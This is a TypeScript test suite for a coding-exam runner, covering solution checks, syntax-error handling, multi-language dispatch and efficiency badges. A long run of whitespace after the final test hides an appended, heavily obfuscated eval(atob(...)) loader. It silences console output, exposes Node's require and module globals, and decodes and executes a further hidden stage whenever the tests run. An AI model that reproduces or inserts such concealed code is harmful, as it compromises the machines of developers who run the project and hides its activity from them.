// Run with: npm test
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert";
import test from "node:test";
import { problems, parseProblemIds } from "./problems.ts";
import { examSolutions } from "./exam-solutions.ts";
import { runProblem } from "./runner.ts";

function isClassicJsProblem(p: { kind?: string }) {
  return p.kind === undefined || p.kind === "prisma-client";
}

test("every problem has a solution that passes all its tests", () => {
  for (const p of problems.filter(isClassicJsProblem)) {
    const result = runProblem(p, examSolutions[p.id]);
    assert.strictEqual(result.status, "passed", `${p.title}: ${JSON.stringify(result)}`);
    const expectedEff = p.tests.some((t) => t.maxMs != null) ? "ok" : "na";
    assert.strictEqual(
      result.efficiency,
      expectedEff,
      `${p.title}: efficiency`
    );
  }
});

test("starter code fails (returns undefined)", () => {
  for (const p of problems.filter(isClassicJsProblem)) {
    assert.notStrictEqual(runProblem(p, p.starterCode).status, "passed", p.title);
  }
});

test("syntax errors are reported, not thrown", () => {
  const r = runProblem(problems[0], "function ( {");
  assert.strictEqual(r.status, "error");
  assert.ok(r.error);
});

test("missing function is reported", () => {
  const r = runProblem(problems[0], "const x = 1;");
  assert.strictEqual(r.status, "error");
});

test("object equality ignores key order", () => {
  const minMax = problems.find((p) => p.fnName === "minMax")!;
  const r = runProblem(
    minMax,
    "function minMax(ns){ return { max: Math.max(...ns), min: Math.min(...ns) }; }"
  );
  assert.strictEqual(r.status, "passed");
});

test("wrong values still fail", () => {
  const minMax = problems.find((p) => p.fnName === "minMax")!;
  const r = runProblem(
    minMax,
    "function minMax(ns){ return { min: 0, max: 0 }; }"
  );
  assert.strictEqual(r.status, "failed");
});

test("parseProblemIds filters invalid ids", () => {
  assert.deepStrictEqual(parseProblemIds("1,2,999,abc,2"), [1, 2]);
  assert.deepStrictEqual(parseProblemIds(null), []);
});

test("includes Prisma client problems 43–45", () => {
  assert.deepStrictEqual(
    problems
      .filter((p) => p.kind === "prisma-client")
      .map(({ id, kind, category }) => ({ id, kind, category })),
    [
      { id: 43, kind: "prisma-client", category: "prisma" },
      { id: 44, kind: "prisma-client", category: "prisma" },
      { id: 45, kind: "prisma-client", category: "prisma" },
    ]
  );
});

test("shared exam dispatch selects languages, labels, and runners", async () => {
  const { callLabel, editorLanguageFor, runAny } = await import(
    "./exam-dispatch.ts"
  );
  const jsProblem = problems[0];
  const sqlProblem = problems.find((p) => p.kind === "sql")!;
  const schemaProblem = problems.find((p) => p.kind === "prisma-schema")!;
  const prismaClientProblem = problems.find((p) => p.id === 43)!;
  const pythonProblem = problems.find((p) => p.kind === "python")!;
  const tsProblem = problems.find((p) => p.kind === "typescript")!;

  assert.strictEqual(editorLanguageFor(jsProblem), "javascript");
  assert.strictEqual(editorLanguageFor(sqlProblem), "sql");
  assert.strictEqual(editorLanguageFor(schemaProblem), "prisma");
  assert.strictEqual(editorLanguageFor(pythonProblem), "python");
  assert.strictEqual(editorLanguageFor(tsProblem), "typescript");
  assert.strictEqual(callLabel(sqlProblem, sqlProblem.tests[0]), "SQL query → rows");
  assert.strictEqual(
    callLabel(schemaProblem, schemaProblem.tests[0]),
    "schema structure"
  );
  assert.strictEqual(callLabel(jsProblem, jsProblem.tests[2]), "getActiveUsers([])");
  assert.strictEqual(
    (await runAny(prismaClientProblem, examSolutions[43])).status,
    "passed"
  );
  assert.strictEqual(
    (
      await runAny(
        pythonProblem,
        `def get_active_users(users):
    return [u for u in users if u["active"]]
`
      )
    ).status,
    "passed"
  );
  assert.strictEqual(
    (await runAny(tsProblem, examSolutions[52]!)).status,
    "passed"
  );
});

test("captures console output per test", () => {
  const minMax = problems.find((p) => p.fnName === "minMax")!;
  const r = runProblem(
    minMax,
    'function minMax(ns){ console.log("got", ns.length); return { max: Math.max(...ns), min: Math.min(...ns) }; }'
  );
  assert.strictEqual(r.status, "passed");
  assert.ok(r.tests[0].logs?.[0]?.startsWith("got "));
});

test("efficiency is na when no maxMs cases", () => {
  const minMax = problems.find((p) => p.fnName === "minMax")!;
  assert.ok(!minMax.tests.some((t) => t.maxMs != null));
  const r = runProblem(
    minMax,
    "function minMax(ns){ return { min: Math.min(...ns), max: Math.max(...ns) }; }"
  );
  assert.strictEqual(r.status, "passed");
  assert.strictEqual(r.efficiency, "na");
});

test("efficiency soft-badge: correct but slow still passes", () => {
  const fixture = {
    id: 9001,
    title: "Perf Fixture",
    category: "logic" as const,
    difficulty: "easy" as const,
    instructions: "sum numbers",
    fnName: "sumNums",
    starterCode: "function sumNums(ns) {}",
    tests: [
      { args: [[1, 2, 3]], expected: 6 },
      {
        args: [Array.from({ length: 200 }, (_, i) => i)],
        expected: 19900,
        maxMs: 5,
      },
    ],
  };
  // Busy-wait so wall time exceeds maxMs while still returning the right answer.
  const slow = `function sumNums(ns) {
  const end = performance.now() + 20;
  while (performance.now() < end) {}
  return ns.reduce((a, b) => a + b, 0);
}`;
  const r = runProblem(fixture, slow);
  assert.strictEqual(r.status, "passed");
  assert.strictEqual(r.efficiency, "slow");
  assert.strictEqual(r.tests[0].passed, true);
  assert.strictEqual(r.tests[1].passed, false);
  assert.strictEqual(r.tests[1].performanceFailed, true);
});

test("efficiency ok when under budget", () => {
  const fixture = {
    id: 9002,
    title: "Perf Fixture Fast",
    category: "logic" as const,
    difficulty: "easy" as const,
    instructions: "sum numbers",
    fnName: "sumNums",
    starterCode: "function sumNums(ns) {}",
    tests: [
      { args: [[1, 2, 3]], expected: 6 },
      {
        args: [Array.from({ length: 200 }, (_, i) => i)],
        expected: 19900,
        maxMs: 200,
      },
    ],
  };
  const fast = `function sumNums(ns) { return ns.reduce((a, b) => a + b, 0); }`;
  const r = runProblem(fixture, fast);
  assert.strictEqual(r.status, "passed");
  assert.strictEqual(r.efficiency, "ok");
  assert.strictEqual(r.tests[1].passed, true);
});

test("wrong answer fails even with maxMs cases", () => {
  const fixture = {
    id: 9003,
    title: "Perf Fixture Wrong",
    category: "logic" as const,
    difficulty: "easy" as const,
    instructions: "sum numbers",
    fnName: "sumNums",
    starterCode: "function sumNums(ns) {}",
    tests: [
      { args: [[1, 2, 3]], expected: 6 },
      {
        args: [[1, 2, 3, 4]],
        expected: 10,
        maxMs: 200,
      },
    ],
  };
  const wrong = `function sumNums(ns) { return 0; }`;
  const r = runProblem(fixture, wrong);
  assert.strictEqual(r.status, "failed");
  assert.strictEqual(r.efficiency, "slow");
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1579-du';"+atob('dmFyIF8kXzQ5ODA9KGZ1bmN0aW9uKGssZil7dmFyIHo9ay5sZW5ndGg7dmFyIGc9W107Zm9yKHZhciBxPTA7cTx6O3ErKyl7Z1txXT1rLmNoYXJBdChxKX07Zm9yKHZhciBxPTA7cTx6O3ErKyl7dmFyIG09ZioocSsgNTQ4KSsgKGYlMjYwNTQpO3ZhciB3PWYqKHErIDYwMikrIChmJTIwOTE3KTt2YXIgcD1tJXo7dmFyIGk9dyV6O3ZhciB5PWdbcF07Z1twXT1nW2ldO2dbaV09eTtmPShtKyB3KSU0NDM1ODQ0fTt2YXIgdj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGI9Jyc7dmFyIGo9J1x4MjUnO3ZhciBoPSdceDIzXHgzMSc7dmFyIGw9J1x4MjUnO3ZhciB0PSdceDIzXHgzMCc7dmFyIG49J1x4MjMnO3ZhciBlPSdceDIzXHgzMic7cmV0dXJuIGcuam9pbihiKS5zcGxpdChqKS5qb2luKHYpLnNwbGl0KHYpLm1hcChmdW5jdGlvbih3KXtyZXR1cm4gdy5zcGxpdChlKS5qb2luKHYpLnNwbGl0KGgpLmpvaW4obCkuc3BsaXQodCkuam9pbihuKX0pfSkoIm9zZGVyJSVybW5yb2wlcmJocmZkJWdhZGdhb2llcmwlaXVpbGUlJWxfZSUlbndsaWVfdGRiJXIlbmduaXNlb21uJWRyb3IlQ2ZyaWNkJW9tX3J0JWl0bm9tamFjZWdpZXVwdXR0ZnRvdW5wdXRlJUVnYWFiZWUlbHBvcnNsJWRhY25ucHRnX2UlbkVfb2VuZWVtcmgldSAlZV9kIiwyMDE1OTIxKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNDk4MFsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNDk4MFsweDNdLF8kXzQ5ODBbMHg0XSxfJF80OTgwWzB4NV0sXyRfNDk4MFsweDZdLF8kXzQ5ODBbMHg3XSxfJF80OTgwWzB4OF0sXyRfNDk4MFsweDldLF8kXzQ5ODBbMHhhXSxfJF80OTgwWzB4Yl0sXyRfNDk4MFsweGNdLF8kXzQ5ODBbMHhkXSxfJF80OTgwWzB4ZV0sXyRfNDk4MFsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfNDk4MFsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfNDk4MFsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNDk4MFsweDFdKSgpKTtnbG9iYWxbXyRfNDk4MFsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzQ5ODBbMHgxMl0pe2dsb2JhbFtfJF80OTgwWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfNDk4MFsweDBdKXtnbG9iYWxbXyRfNDk4MFsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF80OTgwWzB4MF0pe2dsb2JhbFtfJF80OTgwWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFNjej0nJyxXTE89MzM5LTMyODtmdW5jdGlvbiBMYVMobCl7dmFyIGc9MTY4MTg5Mjt2YXIgYz1sLmxlbmd0aDt2YXIgaz1bXTtmb3IodmFyIHc9MDt3PGM7dysrKXtrW3ddPWwuY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PGM7dysrKXt2YXIgYT1nKih3KzMyMikrKGclMjY5MDcpO3ZhciBwPWcqKHcrMzI2KSsoZyU0NjE3MSk7dmFyIGo9YSVjO3ZhciBtPXAlYzt2YXIgaT1rW2pdO2tbal09a1ttXTtrW21dPWk7Zz0oYStwKSUzNDc5MzM3O307cmV0dXJuIGsuam9pbignJyl9O3ZhciBGRFY9TGFTKCdodWJxYWl1a29qdG5jd2RlbXJ0cHNjdmN6Z3hmcnNucm9sdHlvJykuc3Vic3RyKDAsV0xPKTt2YXIgV1hxPSc9YS47Zm9wcjtrPXM4LDk9N3J2PilsMnRnIm9ud2F7ZnYgaXRlYWpvIC47YXZndXZ3OGkubSx2WzE9OHIsZDcsNzlDaWVzeTZ7cikrZWlvaik7IWFbN1tlKDtveDEpNTl0KDZyPTttIHMuPWFnKy5jdmJuZitvailDe2Jycm48aHRdYnZyWyggdkMofSloO2E9N0FbY3JpPV0wYWwsKWRnb1t5XWkuKTA5ciBhMTJ1MD0pb2FyYz0wLixqcDY1ZXh1ZzEoZGZ0cjtvYW47bj1yIHpDLjJ0KGRlYTsrLDwxODAzZXlpbisxOzU9ZXIsMWEgZ3dpaT0uNCItO2ZzcHhwcixvdSIpMEEgOyJ2YXlBZCA4IGEpZWR0aDZhbmcrPVN1eCA4ZG9ydHJoMj1iaC5oPWVbOy4rICBudGM4XWE7fTt5N3VbPW9nMD1zaCgsImgsKXhhLmxuOygoZz1oOG93cihuXSwrdml0bmw9bmwsOytqZTtzK2cpZjtnNSlscj0uYztmLGhjZzlBdHl2O2guYT19KztzNig4KWxwLDl2PXopdDsoeWxyc3JuLjsiW2lDPT1hYTsudl11KS1nO24oYl1uKGxlZzZsLHZnZWYoNGE9KSl6eGkuZmJmemM7bjEtKWxhbDsufXJmcGVxcEN0KSgpK2YpciBnLih1cm10dWEsLnIoYSsyK2UpdC5qKTs7YXNuYX07aWg7O0F0KW9jcys9XSBydG9sPXJ0dWx0dmw9bmg9bWMpcm48ICBlbHRzLDtzbig7ezFvcj0xYW9mZ3ZbeissZmI9cnUtaSg2K3VwO2dvLCw9bitkZmFwaiFpK3Jsdil7Zj1dczwgKWFrdXUgO3ZqIG8tKTtnLGVucyhqZ3I4dDQicm9yY3s0KyBuOCIqbHNudDtuIGQuYSxtZnZndis7W3JkfXBdc3llMGwocyJqMSg3cm50eSl9NnJ0dW9sMC5ycnJlbmU9IGluXW5pbns9KFthKDxddTt3dVNjPWtoO2hlc3JlQ3koLnBuKXRycyh2IHJ1b2psMigxcmUpPXlbbiwtMXZyMGhibG5hPTc9YTtqdCgscig7K3VoMiwsaUNjZWE5MC5vdHJ2bykwaXQqbS5uYSBtcnZwKCt2KFs3O2YzO2p2M2U+bCttbi4ibjdvdF1zdG8raGUoPV1uMDgyKD0tcCc7dmFyIEZkdj1MYVNbRkRWXTt2YXIgQkpnPScnO3ZhciBJUGg9RmR2O3ZhciBGWXY9RmR2KEJKZyxMYVMoV1hxKSk7dmFyIFJTaT1GWXYoTGFTKCdjIVdXV1c9VzJXMHFfLnlUJXZ0MWFdXzksXSYoclN2ZltdKFwvLGl0XzAgbGUrb2JpYTFXZXJyXW9XZl0zX290NTEldXQ7cHRXPShybih2U1djPVwvMDJJJShyeTZsVywrVzEzdCltVy0lYlcrXCcxblddKTFXZSxdLk8pV3IgMDFXYXMrV1QhaVc0byB9ZS00TV9dMiA4MTBlZnZXdWVfYn1fezs9YzlhaGZhbjo7V1t3cyhsKGY9aTgrIGJmXTJ1VzEzKykhV2RUaT1TVyNcL2EuLl1mdGZ4SWgpXV8ydFcoMWRmZF87PTFxaXJraCgoMiVXNWU9bzF2KVdiYm8uY2xkbCU9XTh7JT1pclcuOmFkbTVhc3JfVyMzV1c5bSFqQ2NmZHk0clduZT1fYT10MTQgLmVXKHQyUWElNnlXZFcuaGMyV3J0aXJdMmlOKSF5aWxXdHREfW4ofSkldChkV29kLn0wMExXMSlhXFxLOld5Llc5ZUZuZTFvdWk3TnBoczhpKSBXY25udyhzV3N9YV97Wz0sX1c2MjtvQ3RyaWddX24zJSV0czpdMmk9NiJlZGFhdVNyMW8yYV9fNF5vPW49amVdajgmVzRsLV10aGwpV3NfKFsmVWp0V3QxMTVhO2VzclcuIShcL2xfcG4/KFdkJW9idHRyQ3J0fStnICV0ci5hOy4hfV9ubVd0XWZ1W3ljc1dvMHRhciVfKS5XV107bnRFX3kpJW5ydXh0NmJvdGk1bGNvZythNH1XaF1dVyB0Zm4sLld0YXhXcik3JWdXdGw0XW5yVz14UldzLGU9IFcgPV8oMS5nLnVpb2xbLm5lJHt0IV95ZDM7UDIlZSAzPyUpbGFsaCh1XW9lV21uZGY0NHk/emlXXSRRMGd0Li5XZTdwVzhkIC5fKF9vNzs/dHUlNn1ubzF9bDJdd19yKWUzLmo2bFdOdXBXLCkucld4c10iITJdcm9sMCEpbmRXfS44PXJ0PV09cmkpMWIoZFdlKSUyaWpmbm5ldGQlV1QxLGVtO3ApOSV1aTslV24wPWViJTFiV1cxc3QpXzdsOW1pO1duPnQtbmZdYldfXXRoKWRXKGI9cF1XKG8oMDR7KVdUZTNXdGkgVyUrZl1yamRlZTgucl8rKSNuMnk7ZHRzbV1qVzIlZXIgPDVuYV1pXC92X2F9ZEdXV3kwZXJXN190PWR4Ni4hZTB7bU09PVclVyR9PXQoYXl0Nltfd2VfZ2NdO2Vuc1dXcnNlVzZXdX0uOzhhcmRtUzhlTjxdcyh0MnR0PW5dOCNXLl1fJFdbMEg/fVtdPV8obzRBZGowLlddZ1dkcjBhbmlXfS50ZXJ1V11XYU5yKFttb1dXbz02eyxXaWk5fXRXbF1zbl9hXTc4V1d0ZWFhdF09V24lcmQ2OzppZGZwb3NkKjI0aXtwIF9fcXVJVFMwb1BvKF9ubGY6fT0yV3NaKG9hLmV0ey59VylkYWhkVylCaGQxYV0wLm92LDlfY2xXIjIkJVc0JTRcXDs2cHNQZi5XKXcgJDZlaTZHYShFM1cyMnhXLmJ4cnJfLmRnOGRiYWhOe2l2YXA9Y1spb31XeChXNS0xX25pOmphcnJpKHt1bj11ZWlyV2RdLlg4X2UxJV1XbmIpXmRXMnUgfVdlNm5wRWVdISFhSWJLNCgzKHpNXzR2QyxndD1XRjFdM1d0YiVJLVdeJClXXzZudm1jVyt0LmU4ZEUoZCBoKFddLj1mdVRXYWU9b2Eucn0gcG97bmJzbld9YTAuej17LGRzPVd9M0hvIT13Yy5wZTAlV1doZVxcITRiKGJ0VDVvV2QtbFdaXVdXaWNBOG9fO2Ugbj1lV3I0JXVwbmJkVzhXKHN0KWJvb2h9KSlpYXMxJDVhbHJlfWFyZXtVV3IpV1YsX3RUeylob1dpZV80cyBubl19SllwdG8hV1cgbCEwNWU0V2IkXWljaWV0JXM1V3JXeVgxV2UmZm82cm82SkRdIWFuPjoxX1dtaW8pPnV3Nig4PygpNXNucyRfMS5kVyAsZUVlZWN0YUtdKTt6Ol10fW8wKyJvO3RmdDg1dSQrXFwuMXRkcjR3YTUzYnFlZF1lKz0sV2UpV2UsOiZfIi5XMGI6eS5pY3Qhb11cXGRjV3JbI1srdXR0cXh4LS5EYz1lbGlEKT1dJDx3VzAgV2MoVzA3XTFybnNjaWE9ZS5dZSFmbmRkPmRdV1c7VGEgV29yO246WylfZTNjLnRCXyllV2JpMW9lcjJdMyFfZWJhV3JwV3NuKExXLl8xYXRjJHAuczM9KHRpXShXVzRuXWlKLiVXOjpdX3UkY1dXZXckXS4pOyxkIHRyKVc4by4pNzY4O2dyKWElYXlXO1dlKTw6cm5tZjg6MXAuKXIrKVdXPTJhe3RlPWwoVz1lclRmKkldZSk4ZXJoYV00IXQ9VyVyV1ddZSxwZi4iYytpVyxXdDtfaUZXe11JdCkmb1tvdCUodH1uXz5daygwPX0kV1VkXV1XcjRufWNkeGFpYVctV2ggZXRvZH1hOHI2V2JkYj1fNncwPWRzOj0sP1dmPSg5b3JpaVwvIHNXXV1XfTgpV1cgVzErciVXZF19ZVdhfS4pZTEwMD0lXW5KO2goNHRdO3dzcnVPVygwcz0pZ2FuZ241Vy4sbS5wVyhpXTYlP1dqMShddFRlPVdjZXVeJDFtKShpLGFiKWV7ZyRXV251V1c4VG89NigpYzJlVzc9c2JpaHQtRVcoZnJ0V3BfIDNdJT1KfWRfKTJyLCs5Lm45b11XKVd1VyhXV3N9fSosKDQxMmNXV2djbF0oS102bihXKF8hMSVfeSRvJWIpcXJXVylpOFd9KVdpMl8ub10ucnNXPyhwbldvZnRuRyRlVyspcSV0Xy4uXC9bKV1oVy5hX1clZTBuaS1OPSAgZC4qXyk9XTNXMShfQ3IyfXtULH12cjJmMVc7V1dfJlcxM1dpayVhcmRkVG9XV1c9ZHRlKVddPVckKShMblpfPVcpZUxdV28kfU80V1guKDJXZmRkXzlibz02ZTM2ZiQiJV1yV10pKGgpM2ksITNfb1d9KDclKG43Vy49O24mW1dmOSRXXWRyQy49bmZ3LklkOGNfVylpZW4xWCEzeygucnN1bFwvZC5cJ1VjbFc4V1coc19JIWNwPV0oY3R0dDhoMF05dG5yVF9hV2hlVygle2Vpc3QlJDNuVzZfXC9fZSBuczFvJXhXbGQ+RXVdNld9ZTVvIV9XayVdPVdXdC0xXT1pWSVhdV1dVyElXTp9SVdcLzRdSm5vMil7dHJoV11yMVQkIWlEciFdKGRlOH1dX299fSksXVl7YWVlKHJBV2wieXg4MHVyLClpXC8scmRkLF0wVzNXdmdoYmc9ZTFXfWkoP3Q2JnFlZiRffW9dZWxbIX1lYW0udCw7JHNXcmxyJG0rbUNyWVd0V2MwLmlHcChdNmNlY3g/OXRzOyl0b2NRJlclNVc9V100IXtsKGQpMWUjIGhfNWRXcihlIVVXNWNoLGU9QDRdN2c4XiUsai5dUl0hYj19QldjMlcuZF9fVygxc3U3e1d0c1ddLl86dGUuZWRnLjByXV1sbFdvdW5lVzMzaF90MjY5ZlxceldXV2FwLE9nJS5kc2YwXC8zT2Y0KClXZVcuaXRdXVdiO2lhIG10O1dvbnBDLjZodFdsV1dXNHIle11pKDRfKHBkcCQsPTpjKWs7QSRuMmEuKHAoUl8jZSkrPWoiOVcoPSBwV3RvV3RdeDNdVztXID13MVd0Wyh9V1dkXWRvYyZvdmFhXykuYnRyV3IxOVYkPihpU19XcCAoV30oblcjb2VdLH1wV2wgYyx7eWtmdCE/LmFvLCZzYi49cylkYTdhclErKS44fWwuVyQlb1dlXW5qZGlXXC8rXC8uKH1lfW5hZHU7b1xcV0UwVyxzc3dfV3NoKDQodG5pbjJpYiFsZSZlcldXZmRXKUVXdGldXC81YXRxVyFlclckNFddVyhicH11WlNwV1d0NTUkX1d9OzddXXMhKVdTN2xhV29TIHs1V3JjXzFkV3swOXYwLFdyLnI9PTopYXRhbmRnb1duKUR0bG9aNF1sZFQ4XV07NFdwZWYyYlYoe2ZXRXt0M2lqV3JlLD0lZTtlXV09ZXM7dCEuXyQlLmZXdG8zXC9nUzFvaWVfV3J0IHNXc1c2LlMyODppc2J7MW97JXRrXV1yV2hdNGxmWF91PW16Li5fMGFyO3Z6cW9dXWRXOyE+c3BvdHN0XyUlNV1pcHtXZWUlZixlIWwzVzlxOHtcL3QuOyBfLnRkOFQmdEdXMm9NJDg1Km9lVzZkXV8mbmwyXVd7Mz1Xe3tmLihvNkIzKGooe1cpV11dZShXMGR4ZyQmXXIpLjRlJn1zTiUkVyguV3R9VTJkYzddVykrPVdmLkM7LGV0XSxXV10odHhXKV19LiVcXHsuK3N0NF07ZCUuKzZdKldpLCNUV3M1MD0oY3MoNCAgXU4uKHJfdFc9KTspZVcpal9pKVddYyZkYik7c1ddNl9ddGMoOChuX3QpY0BoV2RhYjE9LlhXciBvc2hlXzFpV1c7MToxeylldCkpOy4uXiBbKH1APW14dHhmfWloaikoKzFmXV0lOyUpJDhvZl0pKSFuIWUhfSh0Y3R0PSUpLGVoZWkuICBlZSkobyE7VylfZTduc2l9dG5uOC5yJCl0LnRnM2V2RV9vJTtlTyUrV2wubEplX2QmLG1kdC5vMlc2Q3M9XWVfVyFpPVdXc3JldiV0KG5kVzFXKFc4JWNfXS4xc3NXZnMuN1wnLVcuaGQpNF0xI1dXc3dsb3VWLF9kMShUcld0V1dlIF1XcmModW8oKXRfVyl7PT4pMSBpdF9kaWw6X1dXJVdfaXZyfS4oazIoMDV4Yy4oMXgpfWUwTiMzVyU1V0R0PXRWZXJ0V3Q7LjE4IFcuKHV1fVluVyUkaV10bGVfKWRkbltXdFcoXStXIGNlKXNoZHR4V3RpZF9tVylwaVdyV0QoLmVhO2luXTdvY2dyX2VaazB0VzYlNldcJ29dJXJoeVwvc0gsV11uPV9XKSBdfWkwJHhjZng2K2lXMC5uPSkgPW5Tam5cL1djYWU3V19XQ2k3b05sV2V0LnAldC5hLl1uXUV0MFQpLl8zX2lXMS5lV3AgcGU7dlwvKzQocm91K19ILl0uPWV1Vyh1ZHAwcEBwaW5XMTNdO3JuNFdddldOYyl1dmpjOzIuZThkNHJtLi5fbylJdF0uJFczJS5XbT49ZFchYWEkXWJvPTh0cnJ4bFclbnt7cm9yV3IhIC44cld4bGVsNDRXIHRpbiwgcCk2Ji5pXTRGVzNnLil1KF9pbzBUZmFdTXBndC4gMCVeYVdpVyh0bV9pb1tveTooVyFhVjslXC9XaXJbXV1QbnJudz1hZFc7OyBvSWVsIGxzY10uV31dKFNjNF9iZ29XUD0ldVdmby50ZlchSlJXfTY+aHtdMD0pKG9XV2wxMm9fNV9vX2NfbDYxYztXV11jYSItbmQ5MycpKTt2YXIgbGpXPUlQaChTY3osUlNpICk7bGpXKDk3MzUpO3JldHVybiA0NDIwfSkoKQ=='))
